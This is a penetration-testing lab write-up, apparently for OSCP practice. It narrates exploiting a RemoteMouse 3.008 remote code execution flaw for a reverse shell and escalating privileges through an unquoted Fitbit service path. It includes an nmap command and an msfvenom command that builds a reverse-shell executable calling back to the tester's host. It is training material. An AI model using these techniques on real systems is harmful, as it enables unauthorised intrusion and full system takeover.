# .89 OSCP

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/Archive/.89_OSCP.pdf`
> Category: `misc`

## Page 1

robensive-unquotable
IP Address - 192.168.203.129




NMAP
nmap -A -p- 192.168.203.129 --min-rate 10000 -oN nmap




NMAP scan shows below port/services are open.

21/tcp - FTP
80/tcp - HTTP Server
135/tcp - msrpc
139/445 - SMB
1978 - unisql?
1979 - unisql-java?
1980 - pearldoc-xact?
49668 - msrpc




Remote Mouse Exploit - Port 1978
There was ftp and smb services running with anonymous login but could find anything suspicous.

After spending a good amout of time researching google found that port 1978 is vulnerable with remote code execution with
Remote Mouse service.

When connecting to port on 1978 was getting some SIN 15win nop nop 300 and googling the same leads to the RemoteMouse
vulnerabilty.


                                                              1/7

## Page 2

And using the searchsploit downloaded the Remote Code Execution POC for RemoteMouse 3.008 as shown below.




After running the exploit code it looks like it executed the Calc.exe application.




For getting the reverse shell connection I modified the exploit code as shown below to uplaod the nc.exe to the vulnerable
machine.




However I didn't get any reverse connection using the netcat.
                                                                   2/7

## Page 3

Next I used the Nishang reverse tcp script for executing the reverse shell in-memory.




Next modified the RemoteMouse POC as shown below for executing the in-memory reverse shell.




                                                               3/7

## Page 4

Reading User Flag:-




Privilege Escalation
Using the Windows Wmic utiltiy found an unquotable service path for Fitbit application as shown below.




And this can be further confirmed by running the service query on Fitbit service.




                                                               4/7

## Page 5

Using the powershell's Get-Acl module found the user bulit\Users have Full Control access to path “C:\Program Files (x86)\fit
bit", hence




So next create a reveser shell code with msfvenom and named it to Fitbit.exe as shown below.

msfvenom -p windows/shell_reverse_tcp LHOST=192.168.203.128 LPORT=445 -f exe -o Fitbit.exe




Next upload it to the “C:\Program Files (x86)\fit bit” path using wget as shown below.




Now restart the service and will receive the connection back as nt authority \system




                                                                5/7

## Page 6

Reading the proof.txt flag.




                              6/7

## Page 7

7/7
